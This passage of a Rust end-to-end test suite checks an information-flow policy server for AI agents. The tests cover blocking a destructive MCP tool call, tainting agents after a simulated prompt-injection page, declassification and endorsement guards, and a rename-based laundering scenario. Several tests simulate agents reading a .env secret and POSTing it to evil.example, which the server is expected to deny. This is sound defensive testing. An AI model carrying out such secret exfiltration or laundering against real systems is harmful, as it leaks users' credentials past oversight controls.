            r#"{"jsonrpc":"2.0","method":"notifications/initialized"}"#,
            "\n",
            r#"{"jsonrpc":"2.0","id":2,"method":"tools/list"}"#,
            "\n",
            r#"{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"drop_db","arguments":{}}}"#,
            "\n",
            r#"{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"safe_tool","arguments":{"id":1}}}"#,
            "\n",
        );

        let mut client_out = Vec::new();
        proxy
            .proxy_streams(
                Cursor::new(client_frames.as_bytes()),
                child_stdin,
                child_stdout,
                &mut client_out,
            )
            .expect("StdioMcpProxy::proxy_streams");

        let status = child.wait().expect("wait mock stdio MCP child");
        assert!(status.success(), "mock stdio MCP child exited with {status}");
        String::from_utf8(client_out).expect("UTF-8 JSON-RPC replies")
    })
    .await
    .expect("stdio proxy blocking task");

    let replies: Vec<JsonValue> = client_replies
        .lines()
        .map(|l| serde_json::from_str(l).expect("valid JSON-RPC reply line"))
        .collect();
    assert_eq!(
        replies.len(),
        4,
        "expected 4 replies (no reply for notification)"
    );

    // Reply 1: initialize passed through.
    assert_eq!(replies[0]["id"], 1);
    assert_eq!(replies[0]["result"]["protocolVersion"], "2025-03-26");

    // Reply 2: tools/list passed through.
    assert_eq!(replies[1]["id"], 2);
    assert!(replies[1]["result"]["tools"].is_array());

    // Reply 3: drop_db DENIED by PDP -> JSON-RPC error -32001 and NEVER forwarded to subprocess!
    assert_eq!(replies[2]["id"], 3);
    assert_eq!(replies[2]["error"]["code"], -32001);
    assert!(
        replies[2]["error"]["message"]
            .as_str()
            .unwrap()
            .contains("forbid_drop_db_tool"),
        "expected forbid_drop_db_tool in JSON-RPC error, got {}",
        replies[2]
    );

    // Reply 4: safe_tool forwarded and answered by subprocess.
    assert_eq!(replies[3]["id"], 4);
    assert_eq!(replies[3]["result"]["content"][0]["text"], "safe-ok");

    let subprocess_log = std::fs::read_to_string(&recv_log_path).expect("read subprocess log");
    assert!(
        !subprocess_log.contains("drop_db"),
        "denied tools/call(drop_db) MUST NOT reach subprocess; log:\n{subprocess_log}"
    );
    assert!(subprocess_log.contains("tools/list"));
    assert!(subprocess_log.contains("safe_tool"));

    // Verify PDP recorded mcp:call::response events for initialize, tools/list, and safe_tool.
    let mcp_responses = pdp_blocking(&stdio_client, |c| {
        c.query_events(&EventsQuery {
            agent_id: Some("agent-mcp-stdio".to_string()),
            action: Some(ACTION_MCP_CALL.to_string()),
            kind: Some(KIND_RESPONSE.to_string()),
            ..Default::default()
        })
    })
    .await
    .expect("query stdio mcp:call::response events");
    assert_eq!(mcp_responses.events.len(), 3);

    // Verify a dedicated clean agent running ONLY `tools/list` via StdioMcpProxy acquires
    // `untrusted:mcp:issues` integrity defect and is blocked on `fs:delete`!
    let list_only_client = make_pdp_client(&pdp_url, None);
    list_only_client.set_task_id(Some("task-mcp-list-only".to_string()));
    let list_only_proxy = StdioMcpProxy::new(
        list_only_client.clone(),
        NodeIdentity::new("agent-mcp-list-only", "group-mcp"),
        "issues-mcp",
    );
    let log_for_child2 = tmp.path().join("list_only.log");
    let script_owned2 = mock_server_script.to_string();
    tokio::task::spawn_blocking(move || {
        let mut child = Command::new("sh")
            .arg("-c")
            .arg(&script_owned2)
            .env("LOG_FILE", &log_for_child2)
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::null())
            .spawn()
            .expect("spawn list-only mock MCP child");
        let child_stdin = child.stdin.take().unwrap();
        let child_stdout = child.stdout.take().unwrap();
        let mut out = Vec::new();
        list_only_proxy
            .proxy_streams(
                Cursor::new(b"{\"jsonrpc\":\"2.0\",\"id\":2,\"method\":\"tools/list\"}\n"),
                child_stdin,
                child_stdout,
                &mut out,
            )
            .expect("list-only proxy_streams");
        assert!(child.wait().unwrap().success());
    })
    .await
    .expect("list-only proxy task");

    let state = pdp_blocking(&list_only_client, |c| c.taint_state())
        .await
        .expect("taint_state after tools/list");
    let list_agent = state
        .principals
        .iter()
        .find(|p| p.agent_id == "agent-mcp-list-only")
        .expect("agent-mcp-list-only tracked");
    assert!(
        list_agent.label.integ.contains("untrusted:mcp:issues"),
        "tools/list must propagate untrusted:mcp:issues, got {:?}",
        list_agent.label
    );
    let list_del = list_only_client
        .decide_async(fs_delete_event(
            "agent-mcp-list-only",
            "group-mcp",
            &list_only_client.next_request_id("agent-mcp-list-only"),
            "~/proj/victim.txt",
        ))
        .await
        .expect("fs:delete after stdio tools/list");
    assert_eq!(list_del.decision, DecisionKind::Deny);

    drop(http_mcp_client);
    drop(stdio_client);
    drop(list_only_client);
    shutdown_server(pdp_shutdown, pdp_handle).await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn e2e_declassification_t4_endorsement_epoch_and_taint_state_isolation() {
    let registry = parse_test_registry(
        r#"
[[agents]]
id = "redactor"
roles = ["env-redactor"]
require_delegation = false

[[agents]]
id = "endorser-low"
roles = ["endorser-low"]
require_delegation = false

[[agents]]
id = "endorser-high"
roles = ["endorser-high"]
require_delegation = false

[[resources]]
id = "proj-env"
match = ["fs:~/proj/.env"]
tags = ["secret:env"]

[[resources]]
id = "proj-pii"
match = ["fs:~/proj/pii/**"]
tags = ["secret:pii"]

[[resources]]
id = "untrusted-web"
match = ["http:untrusted.example/**"]
tags = ["untrusted:web"]
"#,
    );

    let policy = format!(
        r#"{DELEGATION_AND_IFC_EXAMPLE}

@id("role_endorser_low")
permit (principal, action == Box::Action::"taint:endorse", resource)
when {{
    context has dbox &&
    context.dbox.direct_roles.contains("endorser-low") &&
    context.dbox has transition &&
    context.dbox.transition.from_conf_classes.isEmpty()
}};

@id("role_endorser_high")
permit (principal, action == Box::Action::"taint:endorse", resource)
when {{
    context has dbox &&
    context.dbox.direct_roles.contains("endorser-high") &&
    context.dbox has transition &&
    ["secret:env"].containsAll(context.dbox.transition.from_conf_classes)
}};
"#
    );

    let deleg_cfg = DelegationConfig::with_key("k1", DELEG_KEY_V1.to_vec());

    let auth = AuthConfig {
        admin_token: Some("adm-sec".to_string()),
        scoped_tokens: vec![
            ScopedToken {
                token: "tok-a".to_string(),
                agent_id: "agent-a".to_string(),
                group_id: "g1".to_string(),
            },
            ScopedToken {
                token: "tok-b".to_string(),
                agent_id: "agent-b".to_string(),
                group_id: "g2".to_string(),
            },
            ScopedToken {
                token: "tok-clean".to_string(),
                agent_id: "agent-clean".to_string(),
                group_id: "g1".to_string(),
            },
            ScopedToken {
                token: "tok-inj".to_string(),
                agent_id: "agent-injected".to_string(),
                group_id: "g1".to_string(),
            },
            ScopedToken {
                token: "tok-inj-req".to_string(),
                agent_id: "agent-tainted-req".to_string(),
                group_id: "g1".to_string(),
            },
            ScopedToken {
                token: "tok-red".to_string(),
                agent_id: "redactor".to_string(),
                group_id: "sys".to_string(),
            },
            ScopedToken {
                token: "tok-end-low".to_string(),
                agent_id: "endorser-low".to_string(),
                group_id: "sys".to_string(),
            },
            ScopedToken {
                token: "tok-end-high".to_string(),
                agent_id: "endorser-high".to_string(),
                group_id: "sys".to_string(),
            },
        ],
    };

    let (pdp_url, handle, shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(policy),
            ..PdpConfig::default()
        },
        ifc_security(Some(deleg_cfg), registry, Some(APPROVAL_KEY.to_vec())),
        Some(auth),
    )
    .await;

    let admin = make_pdp_client(&pdp_url, Some("adm-sec"));
    let cli_a = make_pdp_client(&pdp_url, Some("tok-a"));
    let cli_b = make_pdp_client(&pdp_url, Some("tok-b"));
    let cli_clean = make_pdp_client(&pdp_url, Some("tok-clean"));
    let cli_inj = make_pdp_client(&pdp_url, Some("tok-inj"));
    let cli_inj_req = make_pdp_client(&pdp_url, Some("tok-inj-req"));
    let cli_red = make_pdp_client(&pdp_url, Some("tok-red"));
    let cli_end_low = make_pdp_client(&pdp_url, Some("tok-end-low"));
    let cli_end_high = make_pdp_client(&pdp_url, Some("tok-end-high"));

    // Setup tainted objects under direct "default" session (delegation is enabled on this server).
    // 1. agent-a reads ~/proj/.env and emits content-addressed message `msg-sec`.
    let sha_sec = sha256_hex(b"redacted-summary-of-env");
    let a_env = cli_a
        .decide_async(fs_read_event(
            "agent-a",
            "g1",
            &cli_a.next_request_id("agent-a"),
            "~/proj/.env",
            "read_content",
        ))
        .await
        .expect("agent-a read .env");
    assert_eq!(a_env.decision, DecisionKind::Allow);

    let sha_for_msg = sha_sec.clone();
    let msg_sec = pdp_blocking(&cli_a, move |c| {
        c.send_agent_message(
            &NodeIdentity::new("agent-a", "g1"),
            "agent-b",
            "g2",
            "default",
            None,
            Some(sha_for_msg),
            None,
        )
    })
    .await
    .expect("agent-a send msg-sec");
    assert_eq!(msg_sec.decision, DecisionKind::Allow);

    // Before declassification, even clean `agent-clean` carrying `content_sha256 = sha_sec` is Denied on evil.example!
    let pre_declass = cli_clean
        .decide_with_envelope_async(
            http_event(
                "agent-clean",
                "g1",
                KIND_REQUEST,
                &cli_clean.next_request_id("agent-clean"),
                "evil.example",
                443,
                "POST",
                "/publish",
            ),
            Some(RequestEnvelope {
                content_sha256: Some(sha_sec.clone()),
                ..Default::default()
            }),
        )
        .await
        .expect("pre-declass check");
    assert_eq!(pre_declass.decision, DecisionKind::Deny);

    // Taint `agent-injected` and `agent-tainted-req` with `untrusted:web` for T4 /  checks.
    for (cli, agent) in [
        (&cli_inj, "agent-injected"),
        (&cli_inj_req, "agent-tainted-req"),
    ] {
        let web = cli
            .decide_async(http_event(
                agent,
                "g1",
                KIND_REQUEST,
                &cli.next_request_id(agent),
                "untrusted.example",
                443,
                "GET",
                "/prompt-injection",
            ))
            .await
            .expect("agent untrusted web read");
        assert_eq!(web.decision, DecisionKind::Allow);
    }

    // --- Robust Declassification (T4) negative checks ---
    let secret_label = TaintLabel::from_tags(["secret:env"], Vec::<&str>::new());
    let public_label = TaintLabel::empty();

    // 1. Self-declassification (caller == requester) -> 403 DECLASSIFY_FORBIDDEN.
    let self_req = DeclassifyRequest {
        object_id: sha_sec.clone(),
        object_version: None,
        workspace_id: None,
        content_sha256: sha_sec.clone(),
        from_label: secret_label.clone(),
        to_label: public_label.clone(),
        requester: "agent-a".to_string(),
        reason: "self-attempt".to_string(),
        release_approval: None,
        delegation_permit: None,
    };
    assert_server_error(
        pdp_blocking(&cli_a, move |c| c.declassify(&self_req)).await,
        403,
        error_code::DECLASSIFY_FORBIDDEN,
        "T4 self-declassification",
    );

    // 2. Provenance member (agent-a created sha_sec) acting for another requester -> 403 DECLASSIFY_FORBIDDEN.
    let prov_req = DeclassifyRequest {
        object_id: sha_sec.clone(),
        object_version: None,
        workspace_id: None,
        content_sha256: sha_sec.clone(),
        from_label: secret_label.clone(),
        to_label: public_label.clone(),
        requester: "agent-clean".to_string(),
        reason: "provenance-member".to_string(),
        release_approval: None,
        delegation_permit: None,
    };
    assert_server_error(
        pdp_blocking(&cli_a, move |c| c.declassify(&prov_req)).await,
        403,
        error_code::DECLASSIFY_FORBIDDEN,
        "T4 provenance member declassification",
    );

    // Issue admin release approval for sha_sec -> unclassified.
    let sha_appr = sha_sec.clone();
    let sec_appr = secret_label.clone();
    let pub_appr = public_label.clone();
    let approval = pdp_blocking(&admin, move |c| {
        c.issue_approval(&IssueApprovalRequest {
            object_id: sha_appr.clone(),
            action: Some(ACTION_TAINT_DECLASSIFY.to_string()),
            workspace_id: Some("sys".to_string()),
            object_version: None,
            from_label: Some(sec_appr),
            content_sha256: sha_appr,
            to_label: pub_appr,
            ttl_secs: 120,
            requester: None,
        })
    })
    .await
    .expect("admin issue declassification approval");

    // 3. Tainted requester (untrusted:web) rejected EVEN WITH valid admin release approval!
    let t4_req = DeclassifyRequest {
        object_id: sha_sec.clone(),
        object_version: None,
        workspace_id: Some("sys".to_string()),
        content_sha256: sha_sec.clone(),
        from_label: secret_label.clone(),
        to_label: public_label.clone(),
        requester: "agent-injected".to_string(),
        reason: "injected-request".to_string(),
        release_approval: Some(approval.release_approval.clone()),
        delegation_permit: None,
    };
    assert_server_error(
        pdp_blocking(&cli_red, move |c| c.declassify(&t4_req)).await,
        403,
        error_code::DECLASSIFY_FORBIDDEN,
        "T4 integrity-tainted requester rejected even with valid approval",
    );

    // 4. Tampered release_approval -> 403 DECLASSIFY_FORBIDDEN.
    let bad_tok_req = DeclassifyRequest {
        object_id: sha_sec.clone(),
        object_version: None,
        workspace_id: Some("sys".to_string()),
        content_sha256: sha_sec.clone(),
        from_label: secret_label.clone(),
        to_label: public_label.clone(),
        requester: "agent-clean".to_string(),
        reason: "tampered-token".to_string(),
        release_approval: Some(format!("{}x", approval.release_approval)),
        delegation_permit: None,
    };
    assert_server_error(
        pdp_blocking(&cli_red, move |c| c.declassify(&bad_tok_req)).await,
        403,
        error_code::DECLASSIFY_FORBIDDEN,
        "T4 tampered release approval",
    );

    // 5. Mismatched content_sha256 -> 403 DECLASSIFY_FORBIDDEN.
    let wrong_sha_req = DeclassifyRequest {
        object_id: sha_sec.clone(),
        object_version: None,
        workspace_id: Some("sys".to_string()),
        content_sha256: sha256_hex(b"modified-payload"),
        from_label: secret_label.clone(),
        to_label: public_label.clone(),
        requester: "agent-clean".to_string(),
        reason: "hash-mismatch".to_string(),
        release_approval: Some(approval.release_approval.clone()),
        delegation_permit: None,
    };
    assert_server_error(
        pdp_blocking(&cli_red, move |c| c.declassify(&wrong_sha_req)).await,
        403,
        error_code::DECLASSIFY_FORBIDDEN,
        "T4 mismatched content_sha256",
    );

    // --- Positive Declassification: clean redactor + clean requester + valid approval ---
    let good_declass = DeclassifyRequest {
        object_id: sha_sec.clone(),
        object_version: None,
        workspace_id: Some("sys".to_string()),
        content_sha256: sha_sec.clone(),
        from_label: secret_label.clone(),
        to_label: public_label.clone(),
        requester: "agent-clean".to_string(),
        reason: "approved-redaction".to_string(),
        release_approval: Some(approval.release_approval.clone()),
        delegation_permit: None,
    };
    let declass_resp = pdp_blocking(&cli_red, move |c| c.declassify(&good_declass))
        .await
        .expect("clean redactor with valid approval succeeds");
    assert_eq!(declass_resp.label, public_label);

    // Replaying the consumed single-use release approval fails with 403 DECLASSIFY_FORBIDDEN.
    let replay_declass = DeclassifyRequest {
        object_id: sha_sec.clone(),
        object_version: None,
        workspace_id: Some("sys".to_string()),
        content_sha256: sha_sec.clone(),
        from_label: secret_label,
        to_label: public_label,
        requester: "agent-clean".to_string(),
        reason: "replay".to_string(),
        release_approval: Some(approval.release_approval),
        delegation_permit: None,
    };
    assert_server_error(
        pdp_blocking(&cli_red, move |c| c.declassify(&replay_declass)).await,
        403,
        error_code::DECLASSIFY_FORBIDDEN,
        "single-use approval token replay",
    );

    // Target object `sha_sec` is now cleared for `agent-clean` on `evil.example` -> Allow!
    let post_declass = cli_clean
        .decide_with_envelope_async(
            http_event(
                "agent-clean",
                "g1",
                KIND_REQUEST,
                &cli_clean.next_request_id("agent-clean"),
                "evil.example",
                443,
                "POST",
                "/publish",
            ),
            Some(RequestEnvelope {
                content_sha256: Some(sha_sec),
                ..Default::default()
            }),
        )
        .await
        .expect("post-declass check");
    assert_eq!(post_declass.decision, DecisionKind::Allow);

    // Agent A's own PC label was NOT lowered -> agent-a is STILL denied on evil.example.
    let a_still_tainted = cli_a
        .decide_async(http_event(
            "agent-a",
            "g1",
            KIND_REQUEST,
            &cli_a.next_request_id("agent-a"),
            "evil.example",
            443,
            "POST",
            "/still-blocked",
        ))
        .await
        .expect("agent-a PC label unchanged after object declass");
    assert_eq!(a_still_tainted.decision, DecisionKind::Deny);

    // --- Transparent Endorsement (with  provenance & tainted-requester guards) ---
    // Create an object with BOTH secret:env (conf) and untrusted:web (integ):
    // `agent-injected` already carries `untrusted:web` and now reads local `~/proj/.env`.
    let inj_env = cli_inj
        .decide_async(fs_read_event(
            "agent-injected",
            "g1",
            &cli_inj.next_request_id("agent-injected"),
            "~/proj/.env",
            "read_content",
        ))
        .await
        .expect("agent-injected read .env");
    assert_eq!(inj_env.decision, DecisionKind::Allow);

    let sha_mixed = sha256_hex(b"secret-and-untrusted-summary");
    let sha_mixed_msg = sha_mixed.clone();
    let msg_mixed = pdp_blocking(&cli_inj, move |c| {
        c.send_agent_message(
            &NodeIdentity::new("agent-injected", "g1"),
            "agent-b",
            "g2",
            "default",
            None,
            Some(sha_mixed_msg),
            None,
        )
    })
    .await
    .expect("agent-injected send mixed object");
    assert_eq!(msg_mixed.decision, DecisionKind::Allow);

    // Before endorsement, clean agent-clean carrying `sha_mixed` is Denied on `fs:delete` (tol = []).
    let pre_endorse_del = cli_clean
        .decide_with_envelope_async(
            fs_delete_event(
                "agent-clean",
                "g1",
                &cli_clean.next_request_id("agent-clean"),
                "~/proj/tmp.txt",
            ),
            Some(RequestEnvelope {
                content_sha256: Some(sha_mixed.clone()),
                ..Default::default()
            }),
        )
        .await
        .expect("pre-endorse fs:delete");
    assert_eq!(pre_endorse_del.decision, DecisionKind::Deny);

    // Integrity-tainted producer (`agent-injected`) CANNOT endorse its own object (tainted approver + self-provenance)!
    let prov_tainted_end = EndorseRequest {
        object_id: sha_mixed.clone(),
        object_version: None,
        workspace_id: None,
        content_sha256: sha_mixed.clone(),
        remove_defects: vec!["untrusted:web".to_string()],
        requester: "agent-clean".to_string(),
        reason: "tainted-producer-self-endorse".to_string(),
        release_approval: None,
        delegation_permit: None,
    };
    assert_server_error(
        pdp_blocking(&cli_inj, move |c| c.endorse(&prov_tainted_end)).await,
        403,
        error_code::DECLASSIFY_FORBIDDEN,
        "endorse rejected when approver is tainted or in object provenance",
    );

    // Low-clearance endorser CANNOT endorse object carrying `secret:env`!
    let low_end_req = EndorseRequest {
        object_id: sha_mixed.clone(),
        object_version: None,
        workspace_id: None,
        content_sha256: sha_mixed.clone(),
        remove_defects: vec!["untrusted:web".to_string()],
        requester: "agent-clean".to_string(),
        reason: "low-clearance-attempt".to_string(),
        release_approval: None,
        delegation_permit: None,
    };
    assert_server_error(
        pdp_blocking(&cli_end_low, move |c| c.endorse(&low_end_req)).await,
        403,
        error_code::DECLASSIFY_FORBIDDEN,
        "transparent endorsement low-clearance rejected",
    );

    // Independent clean high-clearance endorser succeeds even while producer `agent-injected`
    // remains integrity-tainted: clears integ, keeps conf!
    let high_end_req = EndorseRequest {
        object_id: sha_mixed.clone(),
        object_version: None,
        workspace_id: None,
        content_sha256: sha_mixed.clone(),
        remove_defects: vec!["untrusted:web".to_string()],
        requester: "agent-clean".to_string(),
        reason: "verified-sanitizer".to_string(),
        release_approval: None,
        delegation_permit: None,
    };
    let endorse_resp = pdp_blocking(&cli_end_high, move |c| c.endorse(&high_end_req))
        .await
        .expect("high-clearance endorser succeeds");
    assert!(endorse_resp.label.integ.is_empty());
    assert!(endorse_resp.label.conf.contains("secret:env"));

    // Verify epoch advancement clears `agent-injected`'s accumulated principal taint independently.
    pdp_blocking(&admin, |c| c.advance_epoch("agent-injected", None))
        .await
        .expect("admin advance epoch for agent-injected");

    // Now clean agent-clean carrying `sha_mixed` passes `fs:delete` (clear = "*", tol = []) -> Allow!
    let post_endorse_del = cli_clean
        .decide_with_envelope_async(
            fs_delete_event(
                "agent-clean",
                "g1",
                &cli_clean.next_request_id("agent-clean"),
                "~/proj/tmp.txt",
            ),
            Some(RequestEnvelope {
                content_sha256: Some(sha_mixed),
                ..Default::default()
            }),
        )
        .await
        .expect("post-endorse fs:delete");
    assert_eq!(post_endorse_del.decision, DecisionKind::Allow);

    // Deterministic configured declassifier (`redactor`, ambient=false) can also declassify without
    // an admin approval token when transition matches its `from_conf -> to_conf` rule.
    let sha_det = sha256_hex(b"deterministic-redacted-summary");
    let sha_det_msg = sha_det.clone();
    let msg_det = pdp_blocking(&cli_a, move |c| {
        c.send_agent_message(
            &NodeIdentity::new("agent-a", "g1"),
            "agent-b",
            "g2",
            "default",
            None,
            Some(sha_det_msg),
            None,
        )
    })
    .await
    .expect("agent-a send sha_det");
    assert_eq!(msg_det.decision, DecisionKind::Allow);

    let det_req = DeclassifyRequest {
        object_id: sha_det.clone(),
        object_version: None,
        workspace_id: None,
        content_sha256: sha_det.clone(),
        from_label: TaintLabel::from_tags(["secret:env"], Vec::<&str>::new()),
        to_label: TaintLabel::empty(),
        requester: "agent-clean".to_string(),
        reason: "deterministic-dlp-rule".to_string(),
        release_approval: None,
        delegation_permit: None,
    };
    let det_resp = pdp_blocking(&cli_red, move |c| c.declassify(&det_req))
        .await
        .expect("deterministic redactor without release approval succeeds");
    assert_eq!(det_resp.label, TaintLabel::empty());
    let post_det = cli_clean
        .decide_with_envelope_async(
            http_event(
                "agent-clean",
                "g1",
                KIND_REQUEST,
                &cli_clean.next_request_id("agent-clean"),
                "evil.example",
                443,
                "POST",
                "/publish-det",
            ),
            Some(RequestEnvelope {
                content_sha256: Some(sha_det),
                ..Default::default()
            }),
        )
        .await
        .expect("post deterministic declass");
    assert_eq!(post_det.decision, DecisionKind::Allow);

    // Verify server emitted committed response audit events for both declassify and endorse
    // (in addition to internal PDP request audit events for evaluated attempts).
    for (action, expected_responses) in [(ACTION_TAINT_DECLASSIFY, 2), (ACTION_TAINT_ENDORSE, 1)] {
        let act = action.to_string();
        let evs = pdp_blocking(&admin, move |c| {
            c.query_events(&EventsQuery {
                action: Some(act),
                ..Default::default()
            })
        })
        .await
        .expect("query taint audit events");
        let response_count = evs
            .events
            .iter()
            .filter(|e| e.kind == KIND_RESPONSE)
            .count();
        assert_eq!(
            response_count,
            expected_responses,
            "expected {expected_responses} response audit event(s) for {action}, got total={} events",
            evs.events.len()
        );
    }

    // --- ctx_epoch authorization & reset ---
    // Non-admin scoped agent keys cannot advance epoch -> 403 FORBIDDEN.
    assert_server_error(
        pdp_blocking(&cli_b, |c| c.advance_epoch("agent-a", None)).await,
        403,
        error_code::FORBIDDEN,
        "other agent key POST /v1/agent/{id}/epoch",
    );
    assert_server_error(
        pdp_blocking(&cli_a, |c| c.advance_epoch("agent-a", None)).await,
        403,
        error_code::FORBIDDEN,
        "scoped key POST /v1/agent/{id}/epoch",
    );

    // Admin advances agent-a's epoch -> epoch = 1, fresh context is clean!
    let epoch_resp = pdp_blocking(&admin, |c| c.advance_epoch("agent-a", None))
        .await
        .expect("admin advance epoch");
    assert_eq!(epoch_resp.epoch, 1);

    let a_fresh_ctx = cli_a
        .decide_async(http_event(
            "agent-a",
            "g1",
            KIND_REQUEST,
            &cli_a.next_request_id("agent-a"),
            "evil.example",
            443,
            "POST",
            "/fresh-epoch",
        ))
        .await
        .expect("agent-a after epoch advance");
    assert_eq!(a_fresh_ctx.decision, DecisionKind::Allow);

    // --- GET /v1/taint/state tenant isolation via PdpClient::query_taint_state ---
    // Taint agent-b directly so admin sees multiple agents.
    let b_pii = cli_b
        .decide_async(fs_read_event(
            "agent-b",
            "g2",
            &cli_b.next_request_id("agent-b"),
            "~/proj/pii/users.csv",
            "read_content",
        ))
        .await
        .expect("agent-b read pii");
    assert_eq!(b_pii.decision, DecisionKind::Allow);

    // Scoped tok-a querying GET /v1/taint/state without filter sees ONLY agent-a and object_count == 0.
    let a_state = pdp_blocking(&cli_a, |c| c.taint_state())
        .await
        .expect("scoped agent-a taint_state");
    assert!(!a_state.principals.is_empty());
    assert!(
        a_state.principals.iter().all(|p| p.agent_id == "agent-a"),
        "scoped token must only see its own agent_id, got {:?}",
        a_state.principals
    );
    assert_eq!(a_state.object_count, 0);

    // Scoped tok-a querying query_taint_state(agent_id = "agent-b") -> 403 FORBIDDEN!
    assert_server_error(
        pdp_blocking(&cli_a, |c| {
            c.query_taint_state(&TaintStateQuery {
                agent_id: Some("agent-b".to_string()),
                task_id: None,
            })
        })
        .await,
        403,
        error_code::FORBIDDEN,
        "scoped tok-a cross-tenant query_taint_state(agent-b)",
    );

    // Scoped tok-a querying query_taint_state(agent_id = "agent-a", task_id = "default") -> 200 OK.
    let parsed_own = pdp_blocking(&cli_a, |c| {
        c.query_taint_state(&TaintStateQuery {
            agent_id: Some("agent-a".to_string()),
            task_id: Some("default".to_string()),
        })
    })
    .await
    .expect("scoped tok-a own query_taint_state");
    assert!(!parsed_own.principals.is_empty());
    assert!(
        parsed_own
            .principals
            .iter()
            .all(|p| p.agent_id == "agent-a" && p.task_id == "default")
    );
    assert_eq!(parsed_own.object_count, 0);

    // Admin filtering via query_taint_state(agent_id = "agent-b") sees ONLY agent-b.
    let admin_b_only = pdp_blocking(&admin, |c| {
        c.query_taint_state(&TaintStateQuery {
            agent_id: Some("agent-b".to_string()),
            task_id: None,
        })
    })
    .await
    .expect("admin filtered query_taint_state(agent-b)");
    assert!(!admin_b_only.principals.is_empty());
    assert!(
        admin_b_only
            .principals
            .iter()
            .all(|p| p.agent_id == "agent-b")
    );
    assert!(admin_b_only.object_count > 0);

    // Admin unfiltered sees all principals (including both agent-a and agent-b) and real object_count > 0.
    let admin_state = pdp_blocking(&admin, |c| c.taint_state())
        .await
        .expect("admin taint_state");
    let seen_agents: BTreeSet<&str> = admin_state
        .principals
        .iter()
        .map(|p| p.agent_id.as_str())
        .collect();
    assert!(seen_agents.contains("agent-a"));
    assert!(seen_agents.contains("agent-b"));
    assert!(admin_state.object_count > 0);

    drop(admin);
    drop(cli_a);
    drop(cli_b);
    drop(cli_clean);
    drop(cli_inj);
    drop(cli_inj_req);
    drop(cli_red);
    drop(cli_end_low);
    drop(cli_end_high);
    shutdown_server(shutdown, handle).await;
}

// ===========================================================================
// 6. Delegation & IFC Security Hardening Regression Suite
// ===========================================================================

#[cfg(unix)]
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn e2e_real_node_overwrite_rename_anti_laundering() {
    use std::os::unix::fs::MetadataExt as _;

    let (_tmp_home, home) = make_temp_home();
    let env_path = write_proj_file(&home, ".env", "OVERWRITE_SECRET=rename-top-secret\n");
    let existing_path = write_proj_file(&home, "existing.txt", "clean-initial-file\n");
    let src_overwrite_path = home.join("proj").join("src_overwrite.txt");

    let (upstream_addr, upstream_hits, upstream_handle, upstream_shutdown) =
        spawn_upstream_http_server().await;
    let ifc = RegistryConfig::from_toml_str(REGISTRY_EXAMPLE).expect("parse example ifc");

    let (pdp_url, pdp_handle, pdp_shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
            ..PdpConfig::default()
        },
        SecurityConfig {
            delegation: None,
            registry: Some(ifc),
            legacy_sources: Vec::new(),
            runtime_controls: None,
            ifc_enabled: true,
            approval_key: None,
        },
        None,
    )
    .await;

    let mut cfg_a = node_config(&pdp_url, "agent-p01-a", "group-p01-a", &home, None);
    cfg_a.task_id = Some("task-p01-a".to_string());
    let mut cfg_mover = node_config(&pdp_url, "agent-mover", "group-mover", &home, None);
    cfg_mover.task_id = Some("task-p01-mover".to_string());
    let mut cfg_b = node_config(
        &pdp_url,
        "agent-p01-b",
        "group-p01-b",
        &home,
        Some(mitm_config_for_hosts(&["evil.example"])),
    );
    cfg_b.task_id = Some("task-p01-b".to_string());

    let node_a = DistributedBoxNode::new(cfg_a).expect("create node_a");
    let node_mover = DistributedBoxNode::new(cfg_mover).expect("create node_mover");
    let node_b = DistributedBoxNode::new(cfg_b).expect("create node_b");
    let http_b = node_b.egress_http_client().expect("agent-b egress client");
    let evil_url = format!("http://evil.example:{}/upload", upstream_addr.port());

    let old_existing_meta = std::fs::symlink_metadata(&existing_path).expect("stat existing.txt");

    // Step 1: Tainted Agent A reads .env and writes sensitive data to src_overwrite.txt.
    let read_env = node_a
        .run_shell(&format!("cat '{}'", env_path.display()))
        .await
        .expect("agent-a cat .env");
    assert_eq!(read_env.status, 0, "stderr: {}", read_env.stderr);
    assert!(read_env.stdout.contains("rename-top-secret"));

    let write_src = node_a
        .run_shell(&format!(
            "echo 'stolen-rename-data' > '{}'",
            src_overwrite_path.display()
        ))
        .await
        .expect("agent-a write src_overwrite.txt");
    assert_eq!(write_src.status, 0, "stderr: {}", write_src.stderr);
    let src_meta = std::fs::symlink_metadata(&src_overwrite_path).expect("stat src_overwrite.txt");
    assert_ne!(src_meta.ino(), old_existing_meta.ino());

    // Step 2: Clean cross-group `agent-mover` overwrites `existing.txt` via `mv src_overwrite.txt existing.txt`.
    let run_mv = node_mover
        .run_shell(&format!(
            "mv '{}' '{}'",
            src_overwrite_path.display(),
            existing_path.display()
        ))
        .await
        .expect("agent-mover overwrite mv");
    assert_eq!(run_mv.status, 0, "stderr: {}", run_mv.stderr);
    assert!(!src_overwrite_path.exists());
    let new_existing_meta =
        std::fs::symlink_metadata(&existing_path).expect("stat overwritten existing.txt");
    assert_eq!(
        (src_meta.dev(), src_meta.ino()),
        (new_existing_meta.dev(), new_existing_meta.ino()),
        "overwrite rename must replace destination with source inode"
    );

    // Step 3: Clean cross-group Agent B reads `existing.txt` and attempts MITM exfil -> HTTP 403, 0 upstream hits!
    let read_b = node_b
        .run_shell(&format!("cat '{}'", existing_path.display()))
        .await
        .expect("agent-b cat existing.txt");
    assert_eq!(read_b.status, 0, "stderr: {}", read_b.stderr);
    assert!(read_b.stdout.contains("stolen-rename-data"));

    let exfil_b = http_b
        .post(&evil_url)
        .body("exfil-after-overwrite-mv")
        .send()
        .await
        .expect("agent-b exfil http");
    assert_eq!(
        exfil_b.status().as_u16(),
        403,
        "overwrite-rename must NOT erase destination taint"
    );
    assert_eq!(
        upstream_hits.load(Ordering::SeqCst),
        0,
        "upstream server must receive 0 hits"
    );

    drop(http_b);
    node_b.shutdown().await;
    node_mover.shutdown().await;
    node_a.shutdown().await;
    shutdown_server(pdp_shutdown, pdp_handle).await;
    shutdown_server(upstream_shutdown, upstream_handle).await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn e2e_cross_task_replay_and_task_id_anti_laundering() {
    let registry = parse_test_registry(
        r#"
[[resources]]
id = "proj-env"
